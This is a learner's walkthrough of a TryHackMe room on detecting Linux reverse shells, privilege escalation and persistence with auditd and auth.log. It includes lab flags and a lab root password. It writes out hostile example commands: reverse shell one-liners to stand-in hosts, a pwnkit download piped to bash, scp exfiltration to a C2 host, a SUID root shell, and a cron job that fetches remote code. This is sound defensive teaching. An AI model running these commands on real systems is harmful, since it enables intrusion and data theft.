# Linux Threat Detection 3

Cover the last stages of attacks on Linux and learn how they look in system logs.

## Task 1: Introduction

### 1. Focus of This Room

* Not every Linux intrusion is an automated SSH brute-force or commodity cryptominer. Some breaches are deliberate, targeted campaigns comparable in sophistication to major Windows intrusions.
* This room explores more complex, manual Linux attack techniques used in targeted intrusions and shows how to spot them using system logs.

### 2. Learning Objectives

* Understand how reverse shells operate in Linux intrusions.
* Understand how attackers escalate privileges (`Privilege Escalation`).
* Examine the five most common Linux persistence techniques.
* Detect those techniques by investigating system logs.

### 3. Prerequisites & Lab Environment Setup

* **Prerequisites:** Complete Linux Threat Detection 2, recall the second half of MITRE ATT&CK tactics (such as `Privilege Escalation`, `Defense Evasion`, `Credential Access`, `Discovery`, `Lateral Movement`, `Command and Control`, `Exfiltration`, `Impact`), and be comfortable with Bash and Linux administration.
* **Lab Access:** Start the Lab Machine (split view or via SSH with username `ubuntu`, password `Secure!`, at `MACHINE_IP`). Run `sudo su` when a task requires working as `root`.

---

## Task 2: Reverse Shells

### 1. Attack Convenience vs. Web / Exploit Limitations

* Logging in via SSH provides a comfortable interactive shell with colors, tab autocompletion, and `Ctrl+C` signal support.
* When Initial Access happens through a web vulnerability or exploit, command execution often suffers from strict constraints:
* Buggy or truncated command output
* Execution delays and timeouts
* Rate limits
* Network restrictions
* Lack of interactive controls such as `Ctrl+C`


* The **TryPingMe** web application (`http://MACHINE_IP:8000`) demonstrates arbitrary command execution through a web input where limitations like missing `Ctrl+C` make sustained work difficult.

### 2. Reverse Shells & Common Linux Methods

* A reverse shell is an outbound connection initiated from the victim back to a listener controlled by the attacker, giving the operator a more usable interactive session and often serving as the only practical way to keep working on the host.
* Three classic Linux reverse shell examples from the task:
* `bash -i >& /dev/tcp/10.10.10.10/1337 0>&1`: Forces the victim to open an outbound TCP connection to `10.10.10.10` on port `1337` and attach an interactive bash shell (`-i`) to stdin/stdout/stderr.
* `socat TCP:10.20.20.20:2525 EXEC:'bash',pty,stderr,setsid,sigint,sane`: Uses `socat` to connect back to `10.20.20.20:2525` and spawn a full PTY (`pty`, `setsid`, `sigint`, `sane`) for better terminal handling.
* `python3 -c '[...] s.connect(("10.30.30.30",80));pty.spawn("bash")'`: Uses Python's `socket` and `pty` modules to connect to `10.30.30.30:80` and spawn a bash shell.

<img width="1036" height="475" alt="reverse shell general " src="https://github.com/user-attachments/assets/8f0e78f5-b549-4064-a382-aa7002b93cc7" />

---

### 3. Detecting Reverse Shells with `auditd`

* In a SOC, reverse shells are usually high/critical priority because they prove the host is already compromised and a human attacker is actively interacting with it.
* `auditd` records process execution (`SYSCALL` / `PROCTITLE`) so analysts can trace both where a reverse shell came from and what commands ran inside it:
* **Finding Reverse Shell Origin (Walking Up the Process Tree):**
1. Search for the suspicious tool/command:
```bash
ausearch -i -x socat

```


Shows `pid=27808` (`socat TCP:10.20.20.20:2525 EXEC:'bash',...`) with parent `ppid=27806` and `uid=serviceuser`.
2. Inspect the parent process (`--pid 27806`):
```bash
ausearch -i --pid 27806

```


Shows `/bin/sh -c ... 127.0.0.1 && socat ...` with parent `ppid=27796`.
3. Inspect the grandparent process (`--pid 27796`):
```bash
ausearch -i --pid 27796

```


Shows `/usr/bin/python3 /opt/trypingme/main.py` running as `serviceuser` proving the reverse shell originated from the TryPingMe web application.


* **Listing Reverse Shell Activity (Walking Down the Process Tree):**
* Once you know the reverse shell's PID (`27808`), list all child commands spawned from it (`--ppid 27808`):
```bash
ausearch -i --ppid 27808 | grep proctitle

```


Reveals post-exploitation commands such as `id`, `uname -a`, and `ls -la ..`.





### How to Answer the Task 2 Questions Step by Step

1. **Question 1 Run `127.0.0.1 && whoami` in the TryPingMe web app. What output do you see after the ping results?**
* Open `http://MACHINE_IP:8000` in your browser (or via AttackBox).
* Enter `127.0.0.1 && whoami` into the ping input field and submit.
* After the ping output finishes, look at the final line(s) returned on the page that string is the username running the TryPingMe process (e.g., `serviceuser` or whichever user `whoami` prints on your instance).
* **Answer:** `svctrypingme`

<img width="1280" height="614" alt="photo_2026-12-16_05-32-17" src="https://github.com/user-attachments/assets/bee5d33e-b8ad-4827-b7ce-938568f41d78" />


**Why the result is `svctrypingme`:**
* First, the 4 lines and statistics from `ping 127.0.0.1` were printed.
* Immediately afterward, `whoami` was executed, printing its result on the final line: `svctrypingme`.
* This name stands for **Service Account for TryPingMe** (`svc` = service + `trypingme` = the application name). In Linux, it is a good security practice to have each web application run under its own dedicated, restricted user account (in this case, `svctrypingme`). This ensures that if the application is hacked, the attacker does not gain control over the entire server (which would otherwise require Privilege Escalation a topic covered elsewhere in this series!).


2. **Question 2 Now try spawning a reverse shell to the imaginary "attacker.thm" address. Run `127.0.0.1 && socat TCP:attacker.thm:1337 EXEC:sh` in the web app. What is the flag returned in the TryPingMe response?**
* Submit `127.0.0.1 && socat TCP:attacker.thm:1337 EXEC:sh` in the TryPingMe input box.
* Because `attacker.thm` is not a live listener on the internet, the connection attempt fails/returns a response containing the `THM{...}` flag right in the web output. Copy the exact `THM{...}` value.
* **Answer:** `THM{revshells_practitioner!}`

<img width="1280" height="521" alt="photo_2026-12-16_05-44-22" src="https://github.com/user-attachments/assets/6da0a391-0668-4bdc-867a-d4695326b57f" />


3. **Question 3 Now look at the exported auditd logs at `/home/ubuntu/scenario`. Which IP spawned a similar reverse shell via the TryPingMe app?**
* Run `ausearch` against the scenario log:
```bash
ausearch -i -if /home/ubuntu/scenario/audit.log -x socat

```


* **Answer:** `10.14.105.255`

<img width="1081" height="836" alt="ip socat " src="https://github.com/user-attachments/assets/3f61b051-7f6d-43ab-83a9-7f50b190cae8" />

---

### Extra SOC / DFIR & Interview Notes

* **MITRE ATT&CK Mapping for Task 2:**
* `T1190` Exploit Public-Facing Application: Abusing the vulnerable TryPingMe input to inject OS commands.
* `T1059.004` Command and Scripting Interpreter: Unix Shell: Executing commands via `/bin/sh` or `bash`.
* `T1095` Non-Application Layer Protocol / Command and Control (C2): Establishing an outbound reverse shell to an attacker-controlled socket.


* **Why `uid=serviceuser` + `ppid` Chain Is Gold for Analysts:** When a web service process (`python3 /opt/trypingme/main.py`) spawns `/bin/sh`, which then spawns `socat`, `nc`, `curl`, or `bash -i`, that parent-child chain is a classic web-to-shell anomaly a web server normally serves HTTP requests, not interactive shells or network listeners/connectors.
* **Oral Assessment Ready Answer (English):**
> *"Web exploits often leave attackers with restricted or non-interactive command execution, so they spawn a reverse shell using tools like `bash`, `socat`, or `python3` to get a full session. In auditd, I trace reverse shells by following `pid` and `ppid` upward to the parent process (such as a web app binary) to confirm the vector, and filtering `--ppid <shell_pid>` to see every command the attacker ran afterward."*



---

## Task 3: Privilege Escalation

### 1. Privilege Escalation Basics

* Another major obstacle attackers face after getting a foothold is insufficient privileges.
* Initial Access rarely equals full system compromise web attacks and service exploits usually land the attacker in a low-privilege service account (such as `www-data` or `svctrypingme`).
* Those service accounts may be restricted to a single directory (such as `/var/www/html`) or lack permission to download, compile, or execute certain tools and read sensitive files.
* To overcome this, attackers perform **Privilege Escalation** to reach `root`. The task shows three classic `IF → THEN` discovery-to-escalation patterns:
* **IF** `uname -a` shows an old, unpatched Ubuntu 16.04 → **THEN** run a kernel/local privilege escalation exploit such as **PwnKit**:
`wget [http://bad.thm/pwnkit.sh](http://bad.thm/pwnkit.sh) | bash`
* **IF** `find /bin -perm 4000` detects an `env` binary with the SUID flag set → **THEN** abuse the SUID misconfiguration to spawn a privileged root shell:
`/bin/env /bin/bash -p`
* **IF** `ls /etc/ssh` exposes an unprotected `ssh-backup-key` file → **THEN** authenticate locally as `root` using that private key:
`ssh root@127.0.0.1 -i ssh-backup-key`

<img width="1289" height="387" alt="privilige escalation general" src="https://github.com/user-attachments/assets/49ff99fc-fe28-4806-91d4-62016704cff7" />

---

### 2. Detecting Privilege Escalation via Surrounding Events

* Detecting Privilege Escalation directly can be difficult because of the sheer variety of methods hundreds of SUID/sudo misconfigurations and thousands of software or kernel vulnerabilities, each exploited differently.
* Instead, a universal detection strategy focuses on the surrounding attack stages before and after escalation:
* **Detection 1: A Spike of Discovery Commands**
```bash
whoami                                    # Returns "www-data" user
id; pwd; ls -la; crontab -l               # Basic initial Discovery
ps aux | egrep "edr|splunk|elastic"       # Security tools Discovery
uname -r                                  # Returns an old 4.4 kernel

```


* **Detection 2: A Download to a Temp Directory (Exploit Staging & Execution)**
```bash
wget http://c2-server.thm/pwnkit.c -O /tmp/pwnkit.c   # Pwnkit exploit download
gcc /tmp/pwnkit.c -o /tmp/pwnkit                      # Pwnkit exploit compilation
chmod +x /tmp/pwnkit                                  # Making exploit executable
/tmp/pwnkit                                           # Trying to use the exploit

```


* **Detection 3: Data Exfiltration With SCP (Post-Escalation `root` Activity)**
```bash
whoami                                    # Now returns "root" user
tar czf dump.tar.gz /root /etc/           # Archiving sensitive data
scp dump.tar.gz attacker@c2-server.thm:~  # Exfiltrating the data

```





### 3. Confirming Privilege Escalation in `auditd` (UID Transition)

* Even without knowing the internal mechanics of a specific exploit like PwnKit, analysts can confirm whether privilege escalation succeeded by comparing the effective user (`uid` / `euid`) in `auditd` before and after the suspicious execution:
1. **Exploit launched as low-privilege user (`uid=serviceuser`):**
```bash
ausearch -i -x pwnkit
# proctitle=/tmp/pwnkit
# ppid=24302 pid=24304 auid=unset uid=serviceuser key=exec

```


2. **Child shell spawned as `root` (`uid=root`):**
```bash
ausearch -i --ppid 24304
# proctitle=bash
# ppid=24304 pid=24310 auid=unset uid=root key=exec

```


3. **Subsequent commands execute under `root` (`uid=root`):**
```bash
ausearch -i --ppid 24310
# proctitle=whoami
# ppid=24310 pid=24312 auid=unset uid=root key=exec

```




* Whenever a child process transitions from `uid=serviceuser` (or `www-data`) to `uid=root` without a normal authenticated login, privilege escalation has occurred.

### How to Find the Answers in `/home/ubuntu/scenario`

Run these commands on your VM to trace the attacker's Discovery, `.env` credential hunt, and Privilege Escalation steps:

1. **List all `proctitle=` entries from the scenario log in chronological order:**
```bash
ausearch -i -if /home/ubuntu/scenario/audit.log | grep "proctitle="

```


2. **Filter specifically for keyword/file searches (`grep`), privilege escalation (`su` / `sudo`), and `.env` access:**
```bash
ausearch -i -if /home/ubuntu/scenario/audit.log | grep -iE "pass|grep|\.env|su |sudo"

```



Map what you find directly to the three questions:

* **Question 1 Which command line was used to look for the "pass" keyword in files?**
* Look at the exact `proctitle=` where the attacker searches recursively from the current directory (`.`) for `"pass"` typically a 4-part command like `grep -ri pass .` or `grep -rn pass .`.
* **Answer:** `grep -rn pass .`

<img width="1137" height="818" alt="grep pass" src="https://github.com/user-attachments/assets/6079391e-051b-458d-840e-c678c7db5ed3" />

---

* **Question 2 Which command line was used to escalate privileges to root?**
* Right after reading `.env` file is the command line for escalate privileges.
* **Answer:** `su root`

<img width="1142" height="837" alt="su root" src="https://github.com/user-attachments/assets/52010378-2be4-4eef-a734-52c65c4367f9" />

---

* **Question 3 Looking at the detected .env file, what was the root password?**
* Check which `.env` file the attacker read in `audit.log` (then inspect that `.env` file on the VM: `cat /opt/trypingme/.env.local` to read the `root` password).
* **Answer:** `nGql1pQkGa`

<img width="1155" height="257" alt="root passwd" src="https://github.com/user-attachments/assets/4dee5103-7130-4907-aace-d6c269d43eed" />

---

### Extra SOC / DFIR & Interview Notes

* **MITRE ATT&CK Mapping for Task 3:**
* `T1082` / `T1083` System & File/Directory Discovery: Running `uname -r`, `find /bin -perm 4000`, or `grep -ri pass .` to locate credentials or escalation paths.
* `T1552.001` Unsecured Credentials: Credentials In Files: Finding hardcoded passwords or secrets inside `.env` configuration files.
* `T1068` Exploitation for Privilege Escalation / `T1548.001` Abuse Elevation Control Mechanism: Setuid and Setgid / `T1078` Valid Accounts: Escalating from a service account to `root` via kernel exploits (PwnKit), SUID binaries (`env`), or recovered passwords (`su root`).
* `T1560.001` & `T1048` Archive Collected Data & Exfiltration Over Alternative Protocol: Archiving `/root` and `/etc/` with `tar` and transferring via `scp`.


* **Key Vocabulary & Concepts for Oral Assessments:**
* `SUID (-perm 4000)`: A special Linux file permission bit (`Set User ID`) that executes a binary with the privileges of the file's owner (often `root`) rather than the user who launched it.
* `.env File`: An environment configuration file commonly used by web apps (Python, Node.js, PHP) to store API keys, database credentials, and secrets — frequently left readable by the web service user.
* `UID Transition`: The clearest `auditd` indicator of privilege escalation tracking a process tree where a parent process has `uid=svctrypingme` (or `serviceuser`) and its child process (`bash`, `sh`, `su`) spawns with `uid=root`.



#### Extra Explaining for SUID:

**SUID** stands for *"Set User ID"* (sometimes written as *"Setuid"*). It is a special permission applied to executable files in Linux and Unix systems.

**What exactly does SUID signify, and how does it work?**
Normally, when you run a program in Linux, it operates with your own privileges (using your UID).
When the SUID bit is set on an executable file (a binary):
The program executes with the privileges of the file's owner, rather than the privileges of the user who launched it.
For example, if a file is owned by `root` and has the SUID bit set, then when an ordinary user (such as `ubuntu` or `svctrypingme`) runs that program, it temporarily operates with `root` privileges.
A typical, legitimate example is the `passwd` command (used by users to change their own passwords). This command needs to write to system files such as `/etc/shadow` which ordinary users cannot access directly; therefore, the file is owned by `root` and has the SUID bit set.

**How can SUID be identified and set?**
In the output of `ls -la`, an `s` (or an `S` if the execute permission is missing) appears in place of the `x` (execute) permission for the owner:
`-rwsr-xr-x 1 root root ... /usr/bin/passwd` the `s` in the third position indicates that SUID is active and that the file is owned by `root`. To search for SUID files (as seen in Task 3):
`find /bin -perm 4000` (or `find / -perm -4000 2>/dev/null`) the number `4000` in octal notation specifically denotes the SUID bit.

**Why is this dangerous in the context of Privilege Escalation (SOC / DFIR)?**
If an SUID-enabled program is owned by `root` and contains a vulnerability or is designed to execute commands/scripts without strict validation (e.g., older versions of `env`, `find`, `vim`, `nmap`, `python`, or a custom SUID script) an attacker can exploit it to obtain an interactive `root` shell (e.g., `/bin/env /bin/bash -p`).
Therefore, for a SOC analyst, the presence of the SUID bit on unusual files especially those located outside standard system directories, or on interpreters and utilities — serves as a significant indicator of Privilege Escalation (MITRE ATT&CK `T1548.001` Abuse Elevation Control Mechanism: Setuid and Setgid).

---

## Task 4: Startup Persistence

### 1. Persistence in Linux

* Standalone Linux servers frequently run for years without a single reboot and are rarely touched unless something breaks.
* Because of this uptime, some threat actors rely on long-running sessions and do not immediately establish persistence. However, attackers aiming for durable, long-term access typically plant one or two backup backdoors.
* Just like on Windows, there are many persistence mechanisms on Linux, starting with the two most common startup/scheduled methods: **Cron** and **Systemd**.

### 2. Cron Persistence (MITRE ATT&CK `T1053.003`)

* Cron jobs are the Linux equivalent of Windows Scheduled Tasks = the simplest way to execute a binary or script on a recurring schedule or at startup, making them the most popular Linux persistence method.
* **Real-World Example 1 APT29 (GoldMax):**
* During a large espionage campaign, APT29 deployed a full-featured malware implant named **GoldMax** (reported by CrowdStrike).
* To survive system reboots, APT29 appended an `@reboot` entry to the user's cron spool file at `/var/spool/cron/<user>`:
```bash
# A line added by APT29 to /var/spool/cron/<user> to run malware on boot
@reboot nohup /home/<user>/.<hidden-directory>/<malware-name> > /dev/null 2>&1 &

```




* **Real-World Example 2 Rocke Cryptominer:**
* After exploiting public-facing services such as Redis or phpMyAdmin, the **Rocke** cryptominer fetches its payload script from Pastebin and writes a system-wide cron file at `/etc/cron.d/root` (reported by Red Canary).
* Rocke takes advantage of this to modify crontabs in these locations:
* `/etc/cron.d/root`
* `/etc/cron.d/apache`
* `/var/spool/cron/root`
* `/var/spool/cron/crontabs/root`


* The `*/10` schedule executes every 10 minutes, automatically re-downloading the script if administrators delete the files:
```bash
# A simplified command that adds the cron job to /etc/cron.d/root
echo "*/10 * * * root (curl https://pastebin.com/raw/1NtRkBc3) | sh" > /etc/cron.d/root

```





### 3. Systemd Persistence (MITRE ATT&CK `T1543.002`)

* Systemd services manage core Linux daemons (DNS, SSH, web servers) through plain-text `.service` unit files stored primarily in `/lib/systemd/system` or `/etc/systemd/system`.
* Once attackers obtain `root` privileges, they can create custom `.service` unit files just like legitimate software.
* **Real-World Example Sandworm (GOGETTER):** The Sandworm threat group created a fake `cloud-online` service to launch its **GOGETTER** malware automatically on reboot (reported by Mandiant):
```ini
# A simplified content of /lib/systemd/system/cloud-online.service file
[Unit]
Description=Initial cloud-online job    # Fake description to mimic a trusted service
[Service]
ExecStart=/usr/bin/cloud-online         # GOGETTER malware disguised as a trusted file

```





### 4. Detecting Startup Persistence

* Because both cron jobs and systemd units are plain-text files, defenders can monitor file writes/modifications with `auditd`, as well as track the management utilities `crontab` and `systemctl`:
* Monitor changes in cron job files: `/etc/crontab`, `/etc/cron.d*`, `/var/spool/cron/*`, `/var/spool/crontab/*`
* Monitor changes in systemd folders: `/lib/systemd/system/*`, `/etc/systemd/system/*`, and less common unit directories
* Monitor related processes: `nano /etc/crontab`, `crontab -e`, `systemctl start|enable <service>`

<img width="1152" height="264" alt="detectin persistence general" src="https://github.com/user-attachments/assets/0b1b37fc-eb72-4c1e-86fd-6df046c3630d" />

---

* **Auditd Detection Examples:**
1. **Tracking file modifications inside `/etc/systemd` (`ausearch -i -f /etc/systemd`):**
```text
type=PROCTITLE msg=audit(09/22/25 16:55:12.740:806) : proctitle=vi /etc/systemd/system/malicious.service
type=PATH msg=audit(09/22/25 16:55:12.740:806) : item=1 name=/etc/systemd/system/malicious.service
type=SYSCALL msg=audit(09/22/25 16:55:12.740:806) : syscall=openat [...] a2=O_WRONLY|O_CREAT|O_EXCL ppid=1265 pid=1310 uid=root exe=/usr/bin/vi key=systemd

```


*(Notice `O_WRONLY|O_CREAT|O_EXCL` on `openat`—this confirms a brand-new `.service` file was created by `root`.)*
2. **Tracking `crontab` execution (`ausearch -i -x crontab`):**
```text
type=PROCTITLE msg=audit(09/22/25 17:25:14.933:807) : proctitle=crontab -e
type=SYSCALL msg=audit(09/22/25 17:25:14.933:807) : syscall=execve [...] ppid=1265 pid=1316 uid=root key=exec

```





### How to Solve Both Questions on Your VM

> **Note:** For Task 4, you are inspecting the live system `auditd` logs (`sudo ausearch -i`, without `-if /home/ubuntu/scenario/audit.log`), because the persistence artifacts were planted on the lab VM itself.

1. **Switch to `root` first:**
```bash
sudo su

```


2. **Find Question 1 The Malware Persisting as a systemd Service:**
* Search the system `auditd` logs for systemd directory/file activity or `systemctl` commands.

  <img width="951" height="828" alt="tux service detected path " src="https://github.com/user-attachments/assets/ba8c9dc8-77d3-4093-b8a5-626697b4ed9e" />

---

* Once you spot the malicious `.service` filename (e.g., `/etc/systemd/system/<name>.service` or `/lib/systemd/system/<name>.service`), read its contents with `cat <path-to-service-file>` and look at the `ExecStart=` line to find the malware binary path (e.g., `/bin/...` or `/usr/bin/...`).
* Run this command:
```bash
sudo cat /etc/systemd/system/tux.service

```

<img width="942" height="268" alt="execstart" src="https://github.com/user-attachments/assets/ac88400b-8446-42c2-aaa0-e6cceb889baa" />

---

* Run that malware binary directly in your terminal to print the first flag (`THM{...}`).
* Run this command and answer the question:
```bash
sudo /var/lib/misc/tux

```


and answer the question: `/etc/systemd/system/tux.service`
and you will see the flag!
* **Answer:** `THM{hidden_penguin!}`

<img width="960" height="226" alt="flag for services" src="https://github.com/user-attachments/assets/cfe996d5-8370-42ac-9b93-0bf01a5fb5f3" />

---

3. **Find Question 2 The Malware Persisting as a cron Job:**
* Search the system `auditd` logs for `crontab` executions or edits to cron directories:
```bash
ausearch -i -x crontab
ausearch -i -f /etc/cron.d
ausearch -i -f /etc/crontab
ausearch -i -f /var/spool/cron

```

<img width="1050" height="485" alt="run auserach crontab " src="https://github.com/user-attachments/assets/b9dcfc55-4f0e-4986-ac26-e325c08e0d73" />

---

* Inspect the cron job entry (`crontab -l`, `cat /etc/crontab`, `ls -la /etc/cron.d/`, or `ls -la /var/spool/cron/crontabs/`) to locate the binary path scheduled by the cron job.
* Then run the command:
```bash
sudo crontab -l

```

<img width="1031" height="566" alt="sudo crontab -l" src="https://github.com/user-attachments/assets/86daae87-f7e3-479a-ab0f-6fb01b95f9e1" />

---

* The very last line from `sudo crontab -l` provides the exact line: `@reboot /usr/sbin/phoenix`. This means that the binary persisting via cron is `/usr/sbin/phoenix`.
* Run this command and answer the question:
```bash
sudo /usr/sbin/phoenix

```


answer the question: `/var/spool/cron/crontabs/root`
* **Answer Flag:** `THM{ressurect_on_reboot!}`

<img width="1033" height="287" alt="flag for crontab" src="https://github.com/user-attachments/assets/c20a65d0-6fae-408b-8e5a-1b9d4ea27bc4" />


---

### Extra SOC / DFIR & Interview Notes

* **Key Cron & Systemd Paths to Memorize for Interviews:**
* **Cron locations:** `/etc/crontab`, `/etc/cron.d/*`, `/etc/cron.hourly|daily|weekly|monthly/*`, `/var/spool/cron/crontabs/*` (Debian/Ubuntu) and `/var/spool/cron/*` (RHEL/CentOS).
* **Systemd locations:** `/etc/systemd/system/*.service` (admin/custom units highest priority!), `/lib/systemd/system/*.service` (package-installed units), and user-level `~/.config/systemd/user/*.service` (which does not even require `root`!).


* **Why `ExecStart=` and `@reboot` Are High-Signal Hunting Targets:** Legitimate services rarely point `ExecStart=` to `/tmp`, `/dev/shm`, `/var/tmp`, hidden dot-directories (`.cache`, `.apt`), or randomly named binaries in `/bin` or `/usr/bin` that lack a package owner (`dpkg -S /usr/bin/<binary>` returns no path found).
* **Oral Assessment Ready Answer (English):**
> *"Two of the most common Linux persistence techniques are Cron jobs (`T1053.003`) and Systemd services (`T1543.002`). Attackers either add scheduled or `@reboot` entries in `/etc/cron.d` or `/var/spool/cron`, or drop custom `.service` unit files in `/etc/systemd/system` or `/lib/systemd/system` pointing `ExecStart=` to a masqueraded payload. In auditd, we catch both by watching file creation/modification syscalls (`openat` with `O_CREAT`) in systemd and cron paths and tracking executions of `crontab` and `systemctl`."*



---

## Task 5: Account Persistence

### 1. Surviving Without Malware (Long-Term Account Access)

* Whereas Task 4 focused on keeping malware running across reboots, **Account Persistence** focuses on maintaining long-term access without leaving malware behind.
* An attacker might want to return weeks or months later to exfiltrate additional data cleanly and quietly.
* How an attacker maintains malware-free access depends heavily on the initial access vector (such as exposed SSH or a breached web application).

### 2. New User Account (MITRE ATT&CK `T1136.001` & `T1098`)

* When SSH is exposed, threat actors may create a new user account, add it to a privileged group (such as `sudo` or `wheel`), and log in later using that account.
1. **Detection & Investigation Workflow:** Check `/var/log/auth.log` for user/group modification utilities such as `useradd` and `usermod`:
```bash
cat /var/log/auth.log | grep -E 'useradd|usermod'

```


In the task example:
* `useradd[27254]` creates a new group (`support`, `GID=1001`) and new user (`support`, `UID=1001`, `GID=1001`, home=`/home/support`, shell=`/bin/bash`).
* `usermod[27258]` adds `support` to both the primary `sudo` group and the `sudo` shadow group.


2. **Reconstruct the surrounding process tree** with `auditd` starting from the parent PID (`27254`):
```bash
ausearch -i --ppid 27254

```





### 3. Backdoored SSH Keys (MITRE ATT&CK `T1098.004`)

* Another way to persist via accounts is implanting an attacker-controlled SSH public key into a user's account so future logins work without a password.
* As seen in Linux Threat Detection 2 with the Dota3 malware, attackers can append their key to a compromised user's key file.
* This is tough for IT teams to spot at a glance because malicious keys sit right alongside legitimate keys in `~/.ssh/authorized_keys`:
```bash
# Adding SSH backdoor to the authorized_keys
root@thm-vm:~$ echo "AAAAC3Nza...IkiINvQt/R" >> ~/.ssh/authorized_keys

# It's hard to guess which key is a backdoor!
root@thm-vm:~$ cat ~/.ssh/authorized_keys
ssh-ed25519 AAAAC3Nza...oh5fpNy1Gi # Legitimate key
ssh-ed25519 AAAAC3Nza...N9a2UYsFpQ # Legitimate key
ssh-ed25519 AAAAC3Nza...IkiINvQt/R # Backdoor key

```


* **Why File Monitoring Beats Process Monitoring Here:**
* By default, authorized SSH public keys live in each user's `~/.ssh/authorized_keys` file.
* Relying only on new process creation events (`execve`) can miss modifications because commands like `echo [key] >> ~/.ssh/authorized_keys` use `echo`, which is a shell builtin inside `bash`—so `auditd` logs `proctitle=bash` rather than a separate `/usr/bin/echo` process.
* Therefore, monitoring file changes (`-f`) on `authorized_keys` is the primary detection method:
```bash
ausearch -i -f /.ssh/authorized_keys

```


*(Or target the specific user path directly, such as `/home/<username>/.ssh/authorized_keys`.)*



### 4. Application Persistence

* Even without cron jobs, systemd services, new users, or SSH keys, attackers can persist inside the application layer — for example, breaching a WordPress administrator account and uploading a **WSO** web shell to execute commands over HTTP/HTTPS.
* Because this persistence lives inside the web application, `auditd` and OS-level system logs often do not see it.
* **SOC takeaway:** If you audit all OS persistence mechanisms and malware still keeps returning, investigate public-facing applications (web shells, plugins, themes, app files, and application access logs).

### How to Answer Both Task 5 Questions on Your VM

Run these commands on your VM (`sudo su` or with `sudo`) to inspect the live authentication and `auditd` logs:

1. **Question 1 Which user was created and added to the sudo group?**
```bash
sudo grep -E 'useradd|usermod' /var/log/auth.log

```


Look for the `useradd` entry creating a new user and the `usermod` entry adding that account to `sudo`. Enter that 6-character username.
* **Answer:** `koichi`

<img width="1016" height="307" alt="koichi user" src="https://github.com/user-attachments/assets/d08a5219-b528-41b5-a79f-66059023f300" />

---

2. **Question 2 Which file was changed to allow SSH key persistence?**
```bash
sudo ausearch -i -f /.ssh/authorized_keys

```


*(If needed, also check with `sudo ausearch -i | grep -i "authorized_keys"`.)*
Look at the `type=PATH` `name=` field for the modified `authorized_keys` file and enter the full path.
* **Answer:** `/root/.ssh/authorized_keys`

<img width="1012" height="314" alt="ssh changed" src="https://github.com/user-attachments/assets/46e49520-4beb-4f0a-865c-fe48e9d7d0d9" />

---

**How exactly do we determine when someone has MODIFIED an SSH persistence file?**
In `auditd`, to verify that a file has been modified (rather than merely read), you should examine the following fields:
* `type=PATH` → `name=.../.ssh/authorized_keys`: The exact path to the file that was accessed.
* `type=SYSCALL` → `syscall=openat` with flags (`a2=...`) indicating write access:
* If it shows `O_RDONLY` → the file was only read (not modified).
* If it shows `O_WRONLY`, `O_RDWR`, `O_CREAT`, `O_APPEND`, or `O_TRUNC` → the file was opened for writing, appending, or creation (meaning it has been modified!).


* `proctitle=` / `exe=` and `auid=` / `tty=`:
In the case of an attacker as opposed to `cloud-init` you will see a command or a shell from a logged-in session (e.g., `proctitle=bash`, `vi`, `nano`, `tee`, `cp`, or `auid=ubuntu` with `tty=pts...`, along with a timestamp predating the attack).
* `key=ssh`: The administrator has configured an audit rule (`-w ... -p wa -k ssh`) that tags any attempt to write (`w`) to or change the attributes (`a`) of `.ssh` files with the key `ssh`.



---

### Extra SOC / DFIR & Interview Notes

* **File-Watch vs. Process-Watch Lesson (`echo` Shell Builtin):** Shell builtins (`echo`, `cd`, `export`, `read`, `umask`) run directly inside the interpreter (`bash` or `sh`) without calling `execve` on an external binary. Watching file paths (`-f` / `type=PATH` with write/create/append syscalls like `openat`) catches modifications even when a shell builtin writes the data.
* **What Else to Check During an Account Persistence Hunt:**
* `/etc/passwd` and `/etc/group` / `/etc/sudoers` / `/etc/sudoers.d/*` for unexpected accounts or passwordless `NOPASSWD` sudo rules.
* All users' `.ssh/authorized_keys` files (not just `root` or `ubuntu`—service or newly created accounts can hold keys too).
* `/var/log/auth.log` for subsequent SSH logins (`Accepted publickey` or `Accepted password`) using the new account or key.


* **Oral Assessment Ready Answer (English):**
> *"Attackers can maintain access without malware by creating a privileged user account (`useradd` + `usermod` into `sudo`, tracked in `/var/log/auth.log` and auditd process trees) or planting an SSH public key in `~/.ssh/authorized_keys`. Because shell builtins like `echo` run inside `bash` without spawning a separate process, monitoring file events on `authorized_keys` with `ausearch -i -f` is essential and if OS persistence checks come up clean, app-layer backdoors like web shells should be investigated next."*

---

## Task 6: Targeted Attacks and Recap

### 1. Targeted Attacks vs. "Hack and Forget"

* In Linux Threat Detection 2, you examined automated `"Hack and Forget"` attacks such as commodity cryptominers that target opportunities indiscriminately and rarely rely on multi-stage techniques like Privilege Escalation.
* By contrast, targeted attacks focus on specific organizations or government entities, are carefully planned, and cause far greater damage making the manual intrusion and log-hunting techniques from this room critical.
* Key themes highlighted in the task's word cloud include long-term attacks, ransomware, espionage, APT groups, ESXi, entry point, persistence, and C2 (`Command and Control`).

### 2. Linux as an Entry Point

* Linux hosts frequently serve as firewalls, web servers, mail servers, and other Internet-facing infrastructure.
* Even in environments where 99% of the infrastructure runs on Windows, compromising a single exposed Linux server can give threat actors a beachhead into the wider corporate network and lead to major Impact.
* **SOC takeaway:** Analysts must defend all major operating systems Windows and Linux alike rather than focusing solely on Windows endpoints.

### 3. Linux in Espionage

* Linux servers often hold sensitive data or operate inside mission-critical environments, making them prime targets for state-sponsored threat groups (`APTs`).
* In the referenced espionage campaign (**Kimsuky APT**, covered by Symantec), threat actors deployed a backdoor across key Linux systems and established persistence using a systemd service named `syslogd` masquerading as a standard logging daemon while leveraging the exact systemd persistence mechanism covered in Task 4.

### 4. Linux in Ransomware & Hypervisors

* Linux ransomware is growing rapidly, with hypervisors (such as ESXi or Linux-based virtualization hosts) acting as high-value targets.
* If an organization runs hundreds of Windows virtual machines (`VMs`) across just a few Linux physical servers / hypervisors, compromising an unsecured hypervisor puts every hosted VM at severe risk allowing attackers to encrypt large portions of the environment from the virtualization layer (as illustrated in the referenced Varonis hypervisor breach scenario).

### 5. Threat Detection Recap & MITRE ATT&CK Coverage

* Completing the Linux Threat Detection rooms equips you to recognize Linux risks and map attacker behavior across the MITRE ATT&CK matrix from Initial Access through Impact (as summarized in the task's MITRE Navigator export).

<img width="1574" height="580" alt="general mittre attack" src="https://github.com/user-attachments/assets/b2ecca14-3572-4921-b6ce-566bb852eeaf" />

---

### Task 6 Questions & Confirmed Answers

* **Does Linux ransomware exist and impact organizations worldwide? (Yea/Nay)** → `Yea`
* **Should you learn Linux threats even if working with Windows? (Yea/Nay)** → `Yea`

---

### Extra SOC / DFIR & Interview Notes

